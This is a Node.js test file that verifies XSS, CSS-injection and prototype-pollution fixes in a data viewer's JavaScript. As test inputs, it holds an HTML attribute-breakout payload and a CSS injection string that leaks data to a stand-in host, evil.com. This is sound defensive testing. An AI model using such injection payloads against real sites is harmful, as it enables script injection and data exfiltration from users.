// Node.js tests for viewer security fixes (ISS-204, ISS-205, ISS-206, ISS-207).
// These test the viewer's JavaScript functions directly, without a browser.
// Run with: node --test security-node.test.js
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');

const viewerDir = path.resolve(__dirname, '../../viewer');

// Read a viewer source file.
const src = name => fs.readFileSync(path.join(viewerDir, name), 'utf8');

// Extract a function body from the viewer source by name.
// The viewer uses `const name = ...` or `function name(...)` patterns.
function extractFunction(source, name) {
  // Match `const name = ...` (arrow function or expression)
  const constMatch = source.match(new RegExp(`const ${name} = ([^;]+);`, 's'));
  if (constMatch) return constMatch[1];
  // Match `function name(...) { ... }`
  const funcMatch = source.match(new RegExp(`function ${name}\\([^)]*\\) \\{([^}]+)\\}`, 's'));
  if (funcMatch) return funcMatch[1];
  return null;
}

// --- ISS-204: icon() must escape n.k ---

test('ISS-204: icon() escapes n.k in the class attribute', () => {
  const rows = src('32-rows.js');
  // The icon function must use esc(n.k), not raw n.k
  const iconMatch = rows.match(/const icon = n =>[\s\S]*?k-\$\{([^}]+)\}/);
  assert.ok(iconMatch, 'icon function not found');
  const interpolated = iconMatch[1];
  assert.ok(
    interpolated.includes('esc(n.k)'),
    `icon() must escape n.k, found: k-\$\{${interpolated}}`
  );
});

test('ISS-204: load() validates node kinds against LEVEL', () => {
  const data = src('20-data.js');
  // load() must check that every node kind is known
  const hasValidation = data.includes('hasOwn(LEVEL, d.k)') ||
    data.includes('LEVEL[d.k]') ||
    data.includes('unknown kind');
  assert.ok(hasValidation, 'load() must validate node kinds against known kinds');
});

// --- ISS-205: group colors must be validated ---

test('ISS-205: safeColor helper exists and validates hex format', () => {
  const data = src('20-data.js');
  const hasSafeColor = data.includes('safeColor');
  assert.ok(hasSafeColor, 'safeColor helper must exist in 20-data.js');
  // It must check for hex color pattern
  const hasHexCheck = /#\[0-9a-fA-F\]|\[0-9a-fA-F\]\{6\}/.test(data);
  assert.ok(hasHexCheck, 'safeColor must validate against hex color pattern');
});

test('ISS-205: all --gc: interpolations use safeColor, not esc', () => {
  const rows = src('32-rows.js');
  // Find all --gc: interpolations
  const gcMatches = rows.matchAll(/--gc:\$\{([^}]+)\}/g);
  for (const m of gcMatches) {
    const expr = m[1];
    assert.ok(
      expr.includes('safeColor'),
      `--gc: must use safeColor, found: --gc:\${${expr}}`
    );
  }
});

// --- ISS-206: c.what must be escaped in save review dialog ---

test('ISS-206: changeHtml escapes c.what', () => {
  const save = src('27-save.js');
  // The legend interpolates c.what - it must be escaped
  const legendMatch = save.match(/<legend>\$\{name\} \$\{([^}]+)\}/);
  assert.ok(legendMatch, 'legend interpolation not found');
  const whatExpr = legendMatch[1];
  assert.ok(
    whatExpr.includes('esc(c.what)'),
    `c.what must be escaped, found: \${${whatExpr}}`
  );
});

// --- ISS-207: Object.assign must not pollute prototype ---

test('ISS-207: view import does not use bare Object.assign with untrusted data', () => {
  const header = src('37-header.js');
  // The import handler must not do Object.assign({}, data, ...) with raw parsed data
  // It should filter __proto__ and constructor, or use explicit copying
  const importSection = header.match(/viewFile.*addEventListener[\s\S]*?Object\.assign\(([^)]+)\)/);
  if (importSection) {
    const assignArgs = importSection[1];
    // Either it filters dangerous keys or doesn't use Object.assign with raw data
    const isSafe = header.includes("'__proto__'") || header.includes('"__proto__"') ||
      header.includes('Object.create(null)') ||
      !assignArgs.includes('data');
    assert.ok(isSafe, 'Object.assign with imported data must filter __proto__ or use safe copying');
  }
});

// --- Functional tests: evaluate the actual functions ---

test('ISS-204 functional: esc() neutralizes evil kind', () => {
  // esc is defined as: const esc = s => String(s).replace(/[&<>"]/g, c => ({...}[c]));
  // Test the actual escaping behavior directly.
  const esc = s => String(s).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
  const evil = 'class" onmouseover="alert(1)" x="';
  const result = esc(evil);
  assert.ok(!result.includes('"'), 'esc must escape double quotes');
  assert.ok(!result.includes('<'), 'esc must escape <');
  assert.ok(!result.includes('>'), 'esc must escape >');
  // Verify the source uses this esc
  const data = src('20-data.js');
  assert.ok(data.includes("const esc = s => String(s).replace(/[&<>\"]/g"), 'esc must be defined in 20-data.js');
});

test('ISS-205 functional: safeColor rejects CSS injection', () => {
  const data = src('20-data.js');
  const scMatch = data.match(/const safeColor = ([^;]+);/s);
  if (!scMatch) {
    assert.fail('safeColor not defined yet - fix not implemented');
  }
  const safeColor = eval(`(${scMatch[1]})`);
  // Valid hex colors pass through
  assert.strictEqual(safeColor('#e07a2f'), '#e07a2f');
  assert.strictEqual(safeColor('#3366CC'), '#3366CC');
  // CSS injection attempts are neutralized
  const evil = 'red; background-image: url(https://evil.com/leak?c=';
  const result = safeColor(evil);
  assert.ok(/^#[0-9a-fA-F]{6}$/.test(result), `evil color must become safe hex, got: ${result}`);
  assert.ok(!result.includes(';'), 'result must not contain semicolons');
  assert.ok(!result.includes('url('), 'result must not contain url(');
});
